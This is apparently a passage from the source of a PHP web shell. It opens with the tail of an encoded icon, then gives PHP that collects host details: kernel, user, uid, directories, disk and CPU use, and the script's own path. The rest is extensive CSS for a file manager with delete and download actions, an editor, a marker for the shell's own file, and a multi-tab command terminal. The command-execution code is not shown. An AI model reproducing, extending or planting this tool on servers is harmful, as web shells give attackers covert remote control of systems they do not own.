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";

$SRV=srvInfo();
$SELF_FILE=basename((string)(isset($_SERVER['SCRIPT_FILENAME'])?$_SERVER['SCRIPT_FILENAME']:''));
if($SELF_FILE==='') $SELF_FILE=basename((string)__FILE__);
$SELF_PATH='';
if(!empty($_SERVER['SCRIPT_FILENAME'])) $SELF_PATH=@realpath($_SERVER['SCRIPT_FILENAME']);
if(!$SELF_PATH) $SELF_PATH=@realpath(__FILE__);
$SELF_PATH=$SELF_PATH?str_replace('\\','/',$SELF_PATH):'';
$INIT=array('name'=>$CONF['name'],'ver'=>$CONF['ver'],
 'uname'=>$SRV['uname'],
 'user'=>curuser(),'uid'=>curuid(),'php'=>PHP_VERSION,
 'cwd'=>$CWD,'home'=>$HOME,'free'=>@disk_free_space($CWD),
 'cpu'=>cpuPct(),'dused'=>dskPct(),
 'self'=>$SELF_FILE,'self_path'=>$SELF_PATH,
 'info'=>$SRV);
$J=json_encode($INIT,JSON_HEX_TAG|JSON_HEX_AMP|JSON_HEX_APOS|JSON_HEX_QUOT|JSON_PARTIAL_OUTPUT_ON_ERROR);
if($J===false) $J='{}';
?>
<!doctype html><html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title><?php echo h($CONF['name']); ?></title>
<link rel="icon" href="<?php echo $HAT; ?>">
<meta name="theme-color" content="#0b0b0f">
<script>var BH_INIT=<?php echo $J; ?>;</script>
<style>
:root{
 --bg:#0b0b0f;--bg2:#101017;--bg3:#17171f;--bg4:#1f1f29;
 --line:#1f1f29;--line2:#2d2d39;--line3:#3c3c4a;
 --fg:#eceef4;--fg2:#b9bcc8;--dim:#7e8290;--dim2:#5a5e6b;
 --acc:#e11d2e;--acc2:#ff3b4e;--accd:#241114;--accb:#4d1c24;
 --ok:#34c77b;--okd:#0e1a12;--okb:#245c33;
 --ui:'Inter','SF Pro Text',-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,'Helvetica Neue',sans-serif;
 --ease:cubic-bezier(.25,.8,.25,1);
 --shadow:0 30px 90px rgba(0,0,0,.75);
 --row-hover:#14141c;--row-hi:var(--accd);--pb-bg:#000;--input-bg:#000;
 --scroll-thumb:#2a2a36;
}
body.light{
 --bg:#f4f5f7;--bg2:#ffffff;--bg3:#eef0f4;--bg4:#e2e5ec;
 --line:#d8dbe3;--line2:#c5c9d4;--line3:#aeb3c0;
 --fg:#1a1d26;--fg2:#3a3f4d;--dim:#6b7280;--dim2:#9ca3af;
 --acc:#c41222;--acc2:#e11d2e;--accd:#fde8ea;--accb:#f5c2c7;
 --ok:#1a9e55;--okd:#e6f7ed;--okb:#8fd9ad;
 --shadow:0 20px 60px rgba(0,0,0,.18);
 --row-hover:#f0f2f6;--row-hi:#fde8ea;--pb-bg:#eef0f4;--input-bg:#fff;
 --scroll-thumb:#c5c9d4;
}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--fg);font:14px/1.5 var(--ui);-webkit-font-smoothing:antialiased;transition:background .12s ease,color .12s ease;padding-bottom:48px}
html.noanim,html.noanim *{transition:none !important;animation:none !important}
::-webkit-scrollbar{width:12px;height:12px}
::-webkit-scrollbar-thumb{background:var(--scroll-thumb);border-radius:6px;border:3px solid var(--bg)}
::-webkit-scrollbar-track{background:transparent}
button,input,textarea{font:inherit;color:inherit;outline:0;background:none;border:0}
::selection{background:var(--acc);color:#fff}
.mono,.num,#crumb,#pbin,#edtx,#edln,#foot,#filter,#mi,#termIn{font-family:var(--ui)}
@keyframes fadeIn{from{opacity:0}to{opacity:1}}
@keyframes winIn{from{opacity:0;transform:translate(-50%,-48%) scale(.98)}to{opacity:1;transform:translate(-50%,-50%) scale(1)}}
@keyframes tabIn{from{opacity:0;transform:translateY(5px)}to{opacity:1;transform:none}}
@keyframes rowIn{from{opacity:0;transform:translateX(-4px)}to{opacity:1;transform:none}}
@keyframes pop{from{opacity:0;transform:translate(-50%,10px) scale(.96)}to{opacity:1;transform:translate(-50%,0) scale(1)}}
@keyframes drain{from{width:100%}to{width:0}}
@keyframes newGlow{0%{background:rgba(225,29,46,.45)}35%{background:rgba(225,29,46,.22)}100%{background:transparent}}
@keyframes slideUp{from{transform:translateY(100%)}to{transform:translateY(0)}}

#loader{position:fixed;inset:0;background:var(--bg);display:flex;flex-direction:column;align-items:center;
 justify-content:center;gap:16px;z-index:9900;transition:opacity .35s var(--ease)}
#loader.off{opacity:0;pointer-events:none}
#loader img{width:64px;height:64px;border-radius:14px}
.lname{user-select:none;-webkit-user-select:none;font-weight:700;letter-spacing:.08em;font-size:16px;padding-left:0}
.lsub{color:var(--dim2);font-size:13px}
#lprog{width:220px;height:3px;background:var(--bg4);border-radius:3px;overflow:hidden}
#lprog i{display:block;height:100%;width:0;background:linear-gradient(90deg,var(--acc),var(--acc2));
 border-radius:3px;transition:width .25s ease}

#head{display:flex;align-items:center;gap:12px;padding:10px 16px;background:var(--bg2);
 border-bottom:1px solid var(--line)}
#head img{width:28px;height:28px;border-radius:8px;user-select:none;-webkit-user-select:none;pointer-events:none;image-rendering:-webkit-optimize-contrast}
#brand{font-weight:800;letter-spacing:.04em;font-size:14px;user-select:none;-webkit-user-select:none;white-space:nowrap}
#brand i{font-style:normal;color:var(--acc)}
#hstat{display:flex;gap:6px;margin-left:auto;align-items:center;flex-wrap:wrap;user-select:none;-webkit-user-select:none}
.hs{display:inline-flex;align-items:center;gap:8px;border:1px solid var(--line2);border-radius:999px;
 padding:5px 12px 5px 8px;color:var(--dim);font-size:12px;background:var(--bg3);max-width:300px;overflow:hidden;
 transition:border-color .15s ease,background .15s ease,box-shadow .15s ease;box-shadow:0 1px 0 rgba(255,255,255,.04) inset;
 user-select:none;-webkit-user-select:none;cursor:default}
.hs:hover{border-color:var(--line3);background:var(--bg4);box-shadow:0 2px 10px rgba(0,0,0,.18)}
.hs .ico{width:22px;height:22px;border-radius:7px;display:flex;align-items:center;justify-content:center;flex-shrink:0}
.hs .ico svg{width:14px;height:14px}
.hs .ico.linux{background:rgba(245,201,106,.12)}
.hs .ico.user{background:rgba(106,169,245,.14)}
.hs .ico.php{background:rgba(136,146,191,.16)}
.hs .ico.cpu{background:rgba(225,29,46,.12)}
.hs .ico.disk{background:rgba(52,199,123,.12)}
.hs b{color:var(--fg2);font-weight:600;font-variant-numeric:tabular-nums}
.hs .uname{overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:160px}
.hs .lbl{color:var(--dim2);font-size:11px;text-transform:uppercase;letter-spacing:.04em}
.hbar{width:56px;height:6px;background:var(--bg4);border-radius:999px;overflow:hidden;border:1px solid var(--line2)}
.hbar i{display:block;height:100%;width:0;border-radius:999px;
 background:linear-gradient(90deg,var(--ok),#7ee2a8);transition:width .6s var(--ease)}
.hbar.cpu i{background:linear-gradient(90deg,var(--acc),var(--acc2))}
.hbar i.warn{background:linear-gradient(90deg,#d8a23d,#f5c96a)}

#navBack,#navFwd{width:30px;height:30px;border-radius:8px;border:1px solid var(--line2);background:var(--bg3);color:var(--fg2);
 display:inline-flex;align-items:center;justify-content:center;cursor:pointer;transition:.12s;flex-shrink:0}
#navBack:hover,#navFwd:hover{border-color:var(--line3);color:var(--fg);background:var(--bg4)}
#navBack:disabled,#navFwd:disabled{opacity:.35;cursor:default;pointer-events:none}
#pb{display:flex;align-items:center;gap:4px;padding:8px 14px;background:var(--pb-bg);border-bottom:1px solid var(--line);flex-wrap:wrap;transition:background .12s ease}
#crumb{display:flex;align-items:center;gap:1px;flex:1;flex-wrap:wrap;min-width:0;font-size:13.5px}
.cr{padding:3px 8px;border-radius:5px;color:var(--fg2);cursor:pointer;transition:.14s;white-space:nowrap}
.cr:hover{background:var(--accd);color:var(--acc2)}
.cr.last{color:var(--acc2);font-weight:600}
.crsep{color:var(--dim2);user-select:none}
#pbin{display:none;flex:1;background:var(--input-bg);border:1px solid var(--acc);color:var(--acc2);font-size:13.5px;padding:4px 8px;border-radius:5px}
.ib{width:32px;height:30px;border:1px solid var(--line2);border-radius:7px;color:var(--fg2);cursor:pointer;
 display:flex;align-items:center;justify-content:center;flex-shrink:0;transition:.14s}
.ib:hover{border-color:var(--acc);color:var(--acc2);background:var(--accd);transform:translateY(-1px)}
.ib.hm:hover{border-color:#f5b93c;color:#f5b93c;background:rgba(245,185,60,.12)}
body.light .ib.hm:hover{background:rgba(245,185,60,.18)}
.ib.tm.on{border-color:var(--ok);color:var(--ok);background:var(--okd)}

#tb{display:flex;gap:7px;align-items:center;padding:9px 14px;background:var(--bg2);border-bottom:1px solid var(--line);flex-wrap:wrap}
.btn{background:var(--bg3);border:1px solid var(--line2);color:var(--fg2);border-radius:7px;padding:7px 13px;
 font-size:12.5px;font-weight:500;cursor:pointer;white-space:nowrap;display:inline-flex;align-items:center;gap:7px;
 transition:all .25s var(--ease)}
.btn:hover{border-color:var(--acc);color:var(--acc2);background:var(--accd);transform:translateY(-1px)}
.btn:active{transform:scale(.96)}
.btn.p{background:var(--acc);border-color:var(--acc);color:#fff}
.btn.p:hover{background:var(--acc2);border-color:var(--acc2);color:#fff}
.btn.d{background:var(--accd);border-color:var(--accb);color:var(--acc2)}
.btn svg{width:15px;height:15px}
.sep{width:1px;height:22px;background:var(--line2);margin:0 4px}
#filter{background:var(--input-bg);border:1px solid var(--line2);border-radius:7px;padding:7px 12px;font-size:12.5px;width:190px;margin-left:auto;transition:border-color .12s ease,background .12s ease}
#filter:focus{border-color:var(--acc)}
#filter::placeholder{color:var(--dim2)}
#themeBtn{margin-left:8px}
#selbar{display:flex;gap:6px;align-items:center;font-size:12.5px;flex-wrap:wrap}
#selbar b{color:var(--acc2)}
#selbar .btn{animation:fadeIn .25s var(--ease) both}

main{padding:12px 14px 8px;max-width:1900px;margin:0 auto}
.tw{overflow:visible;border:1px solid var(--line);border-radius:10px;background:var(--bg2)}
table{width:100%;border-collapse:collapse}
thead th{text-align:left;padding:12px;background:var(--bg3);color:var(--dim);font:700 11px/1.4 var(--ui);
 text-transform:uppercase;letter-spacing:.12em;border-bottom:1px solid var(--line2);white-space:nowrap;
 position:sticky;top:0;cursor:pointer;user-select:none;z-index:2;transition:color .2s}
thead th:hover{color:var(--fg)}
thead th.srt{color:var(--acc2)}
tbody td{padding:9px 12px;border-bottom:1px solid var(--line);white-space:nowrap;overflow:hidden;
 text-overflow:ellipsis;max-width:460px;transition:background .25s var(--ease),color .2s var(--ease);font-size:13.5px}
tbody tr{animation:rowIn .16s var(--ease) both;transition:background .25s var(--ease),transform .18s var(--ease),box-shadow .25s var(--ease)}
tbody tr:hover td{background:var(--row-hover)}
tbody tr:active{transform:scale(.998)}
tbody tr.hi td{background:var(--row-hi)}
tbody tr.new td{animation:newGlow 5s var(--ease) forwards}
tbody tr.self td{background:rgba(225,29,46,.22) !important}
tbody tr.self:hover td{background:rgba(225,29,46,.30) !important}
tbody tr.self .nm{color:#ff5c6c;font-weight:700}
tbody tr.self td{box-shadow:inset 3px 0 0 var(--acc)}
tbody tr:last-child td{border-bottom:0}
.num{text-align:right;color:var(--fg2);font-variant-numeric:tabular-nums}
.fn{display:flex;align-items:center;gap:11px;cursor:pointer;border-radius:6px;padding:2px 4px;margin:-2px -4px;transition:background .2s var(--ease),transform .2s var(--ease)}
.fn:hover{background:rgba(225,29,46,.06)}
.fn:active{transform:scale(.985)}
.fn svg{flex-shrink:0;transition:transform .3s var(--ease);user-select:none}
.fn:hover svg{transform:scale(1.16) rotate(-3deg)}
.fn:hover .nm{color:var(--acc2)}
.nm{font-weight:500;transition:color .2s var(--ease);user-select:text;-webkit-user-select:text}
.pill{font-size:12px;padding:3px 9px;border-radius:5px;background:var(--input-bg);
 border:1px solid var(--line2);color:var(--fg2);font-weight:500;transition:color .25s,border-color .25s,transform .2s var(--ease)}
.pill:hover{transform:translateY(-1px)}
.pill.x{border-color:#2b3a2c;color:#9ad6a4}
body.light .pill.x{border-color:#8fd9ad;color:#1a9e55}
.pill.r{border-color:#3a2b2b;color:#d6a49a}
body.light .pill.r{border-color:#f5c2c7;color:#c41222}
.acts{display:flex;gap:3px;justify-content:flex-end}
.acts button{width:30px;height:28px;border:1px solid transparent;border-radius:6px;color:var(--dim);cursor:pointer;
 display:flex;align-items:center;justify-content:center;transition:all .22s var(--ease)}
.acts button svg{width:16px;height:16px}
.acts button:hover{border-color:var(--line3);color:var(--fg);background:var(--bg3);transform:translateY(-1px)}
.acts button:active{transform:scale(.9)}
.acts button.dl:hover{color:var(--acc2);border-color:var(--accb);background:var(--accd)}
.acts button.rm:hover{color:var(--acc2);border-color:var(--accb);background:var(--accd)}
input.cb{accent-color:var(--acc);cursor:pointer;width:15px;height:15px;vertical-align:middle;transition:transform .2s var(--ease)}
input.cb:hover{transform:scale(1.18)}
input.cb:active{transform:scale(.9)}
.empty{padding:60px;text-align:center;color:var(--dim2)}
.empty b{color:var(--acc2)}

#win{position:fixed;left:50%;top:50%;transform:translate(-50%,-50%);width:min(860px,86vw);height:min(560px,78vh);
 background:var(--bg2);border:1px solid var(--line3);border-radius:12px;display:none;flex-direction:column;
 overflow:hidden;box-shadow:var(--shadow);z-index:9000}
#win.anim{transition:width .18s var(--ease),height .18s var(--ease),border-radius .18s var(--ease),
  left .18s var(--ease),top .18s var(--ease),right .18s var(--ease),bottom .18s var(--ease),
  transform .18s var(--ease),box-shadow .18s var(--ease)}
#win.on{display:flex;animation:winIn .16s var(--ease)}
#win.max{width:100vw;height:100vh;left:0;top:0;transform:none;border-radius:0;border:0}
#win.min{left:12px !important;top:auto !important;right:auto !important;bottom:48px !important;
 width:min(420px,46vw) !important;height:40px !important;transform:none !important;
 border-radius:10px 10px 0 0;box-shadow:0 -4px 24px rgba(0,0,0,.35);z-index:9200}
#win.min #wbody{display:none;opacity:0;pointer-events:none}
#win.min #wbar{border-bottom:0;border-radius:10px 10px 0 0;min-height:40px}
#wbar{display:flex;align-items:center;gap:6px;background:var(--bg3);border-bottom:1px solid var(--line2);
 padding:0 0 0 10px;user-select:none;cursor:default;min-height:32px}
#wolabel{font:700 9.5px/1 var(--ui);letter-spacing:.18em;color:var(--dim2);text-transform:uppercase;white-space:nowrap}
#wbar.drag{cursor:grabbing}
#wtabstrip{display:flex;gap:3px;overflow-x:auto;flex:1;min-width:0;align-items:flex-end}
.wtab{display:flex;align-items:center;gap:5px;padding:4px 6px 4px 8px;border-radius:6px 6px 0 0;
 cursor:pointer;font-size:11.5px;color:var(--dim);white-space:nowrap;flex-shrink:0;
 transition:all .22s var(--ease);border:1px solid transparent;border-bottom:0;margin-top:4px;animation:tabIn .12s var(--ease)}
.wtab:hover{color:var(--fg2);background:var(--bg4)}
.wtab.act{background:var(--bg2);color:var(--fg);border-color:var(--line2);box-shadow:0 -2px 0 var(--acc) inset}
.wtab svg{width:14px;height:14px;flex-shrink:0}
.wtab .tx{width:15px;height:15px;border-radius:3px;color:var(--dim2);display:flex;align-items:center;
 justify-content:center;font-size:12px;line-height:1;transition:.15s}
.wtab .tx:hover{background:var(--acc);color:#fff}
.wtab .dot{width:5px;height:5px;border-radius:50%;background:var(--acc)}
#wbtns{display:flex;gap:3px;padding:0 6px}
.wb{width:26px;height:22px;border-radius:5px;color:var(--dim);cursor:pointer;display:flex;align-items:center;
 justify-content:center;transition:.15s}
.wb:hover{background:var(--bg4);color:var(--fg)}
.wb.x:hover{background:var(--acc);color:#fff}
#wbody{flex:1;display:flex;flex-direction:column;min-height:0}
#winfo{display:flex;align-items:center;gap:12px;padding:6px 12px;border-bottom:1px solid var(--line);flex-wrap:wrap;font-size:11.5px}
#winfo .k{color:var(--dim2)}
#winfo .v{color:var(--fg2)}
#wacts{display:flex;gap:6px;margin-left:auto}
#wacts .btn{padding:5px 11px;font-size:11.5px}
.edw{flex:1;display:flex;background:var(--input-bg);min-height:0;overflow:hidden}
#edln{background:var(--bg3);color:var(--dim2);font-size:12.5px;line-height:1.65;
 padding:10px 8px;text-align:right;user-select:none;border-right:1px solid var(--line);min-width:52px;overflow:hidden;white-space:pre;font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
.edcode{flex:1;position:relative;min-width:0;min-height:0;overflow:hidden}
#edhl{position:absolute;inset:0;margin:0;padding:10px;overflow:auto;white-space:pre;tab-size:4;
 font:12.5px/1.65 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;color:var(--fg);
 pointer-events:none;background:var(--input-bg);z-index:1}
#edtx{position:absolute;inset:0;width:100%;height:100%;padding:10px;resize:none;white-space:pre;overflow:auto;tab-size:4;
 font:12.5px/1.65 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
 background:transparent;color:transparent;caret-color:var(--fg);z-index:2}
#edtx::selection{background:rgba(225,29,46,.35);color:transparent}
/* VS Code-like token colors */
.tok-kw{color:#c586c0}.tok-fn{color:#dcdcaa}.tok-str{color:#ce9178}.tok-num{color:#b5cea8}
.tok-cm{color:#6a9955;font-style:italic}.tok-tag{color:#569cd6}.tok-attr{color:#9cdcfe}
.tok-op{color:#d4d4d4}.tok-var{color:#9cdcfe}.tok-bool{color:#569cd6}.tok-type{color:#4ec9b0}
body.light .tok-kw{color:#af00db}body.light .tok-fn{color:#795e26}body.light .tok-str{color:#a31515}
body.light .tok-num{color:#098658}body.light .tok-cm{color:#008000}body.light .tok-tag{color:#800000}
body.light .tok-attr{color:#ff0000}body.light .tok-var{color:#001080}body.light .tok-bool{color:#0000ff}
body.light .tok-type{color:#267f99}body.light #edtx::selection{background:rgba(0,120,215,.35)}
#wfoot{display:flex;gap:16px;padding:4px 12px;border-top:1px solid var(--line);font-size:11px;color:var(--dim2);background:var(--bg3)}

#foot{
position:fixed;bottom:0;left:0;right:0;z-index:50;background:var(--bg2);border-top:1px solid var(--line);
 padding:6px 14px;font-size:11.5px;color:var(--dim2);display:flex;gap:18px;z-index:5}
#foot span{white-space:nowrap;overflow:hidden;text-overflow:ellipsis}

#toast{position:fixed;bottom:46px;left:50%;transform:translateX(-50%);background:var(--bg3);
 border:1px solid var(--line3);border-radius:10px;padding:14px 26px 16px;font-size:14px;font-weight:500;
 z-index:9600;opacity:0;transition:opacity .25s var(--ease),transform .25s var(--ease);pointer-events:none;
 box-shadow:0 12px 40px rgba(0,0,0,.5);max-width:min(560px,90vw);text-align:center;overflow:hidden}
#toast.on{opacity:1;animation:pop .25s var(--ease)}
#toast.good{border-color:var(--okb);background:var(--okd);color:var(--ok)}
#toast.bad{border-color:var(--accb);background:#241114;color:var(--acc2)}
#toast #ttimer{position:absolute;left:0;bottom:0;height:2px;width:100%;background:currentColor;opacity:.55}
#toast.on #ttimer{animation:drain 2s linear forwards}

#mbk{position:fixed;inset:0;background:rgba(0,0,0,.55);backdrop-filter:blur(2px);display:none;z-index:9700}
#mbk.on{display:block;animation:fadeIn .18s var(--ease)}
#modal{position:fixed;left:50%;top:44%;transform:translate(-50%,-50%);width:min(420px,90vw);
 background:var(--bg2);border:1px solid var(--line3);border-radius:11px;padding:18px;z-index:9701;display:none;
 box-shadow:0 24px 70px rgba(0,0,0,.7);animation:winIn .2s var(--ease)}
#modal.on{display:block}
#mt{font-size:13px;font-weight:600;color:var(--fg);margin-bottom:12px;white-space:pre-wrap}
#mi{width:100%;background:var(--input-bg);border:1px solid var(--line2);border-radius:7px;padding:9px 12px;
 font-size:13px;color:var(--acc2);transition:border-color .12s ease,background .12s ease}
#mi:focus{border-color:var(--acc)}
#mb{display:flex;gap:8px;justify-content:flex-end;margin-top:14px}

/* ===== Terminal floating window (separate from file editor) ===== */
#termwin{position:fixed;left:50%;top:50%;transform:translate(-50%,-50%);width:min(780px,90vw);height:min(480px,72vh);
 background:var(--bg2);border:1px solid var(--line3);border-radius:12px;display:none;flex-direction:column;
 overflow:hidden;box-shadow:var(--shadow);z-index:9100}
#termwin.anim{transition:width .18s var(--ease),height .18s var(--ease),border-radius .18s var(--ease),
  left .18s var(--ease),top .18s var(--ease),right .18s var(--ease),bottom .18s var(--ease),transform .18s var(--ease)}
#termwin.on{display:flex;animation:winIn .16s var(--ease)}
#termwin.max{width:100vw;height:100vh;left:0;top:0;transform:none;border-radius:0;border:0}
#termwin.min{left:auto !important;top:auto !important;right:12px !important;bottom:48px !important;
 width:min(420px,46vw) !important;height:40px !important;transform:none !important;
 border-radius:10px 10px 0 0;box-shadow:0 -4px 24px rgba(0,0,0,.35);z-index:9200}
#termwin.min #twbody{display:none}
#termwin.min #twbar{border-bottom:0;border-radius:10px 10px 0 0;min-height:40px}
#twbar{display:flex;align-items:center;gap:6px;background:var(--bg3);border-bottom:1px solid var(--line2);
 padding:0 0 0 10px;user-select:none;cursor:default;min-height:36px}
#twlabel{font:700 9.5px/1 var(--ui);letter-spacing:.18em;color:var(--dim2);text-transform:uppercase;white-space:nowrap;margin-right:4px}
#twbar.drag{cursor:grabbing}
#ttabstrip{display:flex;gap:3px;overflow-x:auto;flex:1;min-width:0;align-items:flex-end}
.ttab{display:flex;align-items:center;gap:5px;padding:4px 6px 4px 10px;border-radius:6px 6px 0 0;
 cursor:pointer;font-size:11.5px;color:var(--dim);white-space:nowrap;flex-shrink:0;
 transition:all .22s var(--ease);border:1px solid transparent;border-bottom:0;margin-top:4px;animation:tabIn .12s var(--ease)}
.ttab:hover{color:var(--fg2);background:var(--bg4)}
.ttab.act{background:var(--bg2);color:var(--fg);border-color:var(--line2);box-shadow:0 -2px 0 var(--ok) inset}
.ttab .tx{width:15px;height:15px;border-radius:3px;color:var(--dim2);display:flex;align-items:center;
 justify-content:center;font-size:12px;line-height:1;transition:.15s}
.ttab .tx:hover{background:var(--acc);color:#fff}
#twbtns{display:flex;gap:3px;padding:0 6px;align-items:center}
#twbtns .wb{width:28px;height:24px;border-radius:5px;color:var(--fg2);cursor:pointer;display:flex;align-items:center;justify-content:center;flex-shrink:0;
 justify-content:center;transition:.15s}
#twbtns .wb:hover{background:var(--bg4);color:var(--fg)}
#twbtns .wb.x:hover{background:var(--acc);color:#fff}
#twbtns .wb.plus:hover{color:var(--ok);background:var(--okd)}
#twbody{flex:1;display:flex;flex-direction:column;min-height:0}
#tout{flex:1;overflow-y:auto;padding:10px 14px;font:13px/1.5 "JetBrains Mono","Fira Code","Cascadia Code","SF Mono",Consolas,"Courier New",monospace;
 color:var(--fg2);white-space:pre-wrap;word-break:break-all;background:var(--bg)}
body.light #tout{color:var(--fg);background:var(--bg)}
#tout .tc{color:var(--ok);font-weight:600}
#tout .te{color:var(--acc2)}
#tout .tp{color:var(--ok);font-weight:700}
#tout .tcmd{color:var(--fg);font-weight:500}
#tout .tout{color:var(--fg2)}
#tout .ansi-30{color:#555}#tout .ansi-31{color:#ff5555}#tout .ansi-32{color:#50fa7b}
#tout .ansi-33{color:#f1fa8c}#tout .ansi-34{color:#6272a4}#tout .ansi-35{color:#ff79c6}
#tout .ansi-36{color:#8be9fd}#tout .ansi-37{color:#f8f8f2}
#tout .ansi-90{color:#888}#tout .ansi-91{color:#ff6e6e}#tout .ansi-92{color:#69ff94}
#tout .ansi-93{color:#ffffa5}#tout .ansi-94{color:#82aaff}#tout .ansi-95{color:#ff92df}
#tout .ansi-96{color:#a4ffff}#tout .ansi-97{color:#fff}
#tout .ansi-1{font-weight:700}
#tin{display:flex;align-items:center;gap:8px;padding:9px 14px;border-top:1px solid var(--line);position:relative;background:var(--bg2)}
#tin .pr{color:var(--ok);font-weight:700;font:12.5px/1.4 "JetBrains Mono","Fira Code",Consolas,monospace;white-space:nowrap;max-width:42%;overflow:hidden;text-overflow:ellipsis}
#tin .inwrap{position:relative;flex:1;display:flex;align-items:center}
#termIn{flex:1;background:none;color:var(--fg);font:13px/1.4 "JetBrains Mono","Fira Code",Consolas,monospace;caret-color:var(--ok);position:relative;z-index:2}
#tghost{font:13px/1.4 "JetBrains Mono","Fira Code",Consolas,monospace;color:var(--dim2)}
#tghost{position:absolute;left:0;top:50%;transform:translateY(-50%);color:var(--dim2);font-size:12.5px;
 pointer-events:none;white-space:pre;z-index:1;opacity:.55}
#thint{position:absolute;right:12px;bottom:2px;font-size:9.5px;color:var(--dim2);letter-spacing:.08em}

#sysbar{padding:10px 14px 12px;background:var(--bg2);border-bottom:1px solid var(--line);display:flex;flex-direction:column;gap:8px}
#sysbar .srow{display:flex;flex-wrap:wrap;gap:8px;align-items:center}
#sysbar .chip{display:inline-flex;align-items:center;gap:6px;padding:5px 10px;border-radius:8px;
  background:var(--bg3);border:1px solid var(--line);font-size:12px;line-height:1.35;max-width:100%}
#sysbar .chip .k{color:var(--dim);font-size:10px;font-weight:600;text-transform:uppercase;letter-spacing:.04em;flex-shrink:0}
#sysbar .chip .v{color:var(--fg);font-weight:600;word-break:break-word}
#sysbar .chip.wide{flex:1 1 100%}
#sysbar .chip .v.muted{color:var(--fg2);font-weight:500;font-size:11.5px}
#sysbar .pill{display:inline-flex;align-items:center;gap:5px;padding:4px 9px;border-radius:999px;
  background:var(--bg3);border:1px solid var(--line);font-size:11.5px;font-weight:600}
#sysbar .pill .k{color:var(--dim);font-weight:600;font-size:10px;text-transform:uppercase;letter-spacing:.03em}
#sysbar .pill.on{border-color:rgba(80,200,120,.35);background:rgba(80,200,120,.08)}
#sysbar .pill.on .v{color:var(--ok)}
#sysbar .pill.off{border-color:rgba(225,29,46,.3);background:rgba(225,29,46,.08)}
#sysbar .pill.off .v{color:var(--acc2)}
#sysbar .tag{display:inline-block;padding:2px 8px;margin:1px 2px;border-radius:6px;font-size:11px;font-weight:600;
  background:rgba(80,200,120,.12);color:var(--ok);border:1px solid rgba(80,200,120,.25)}
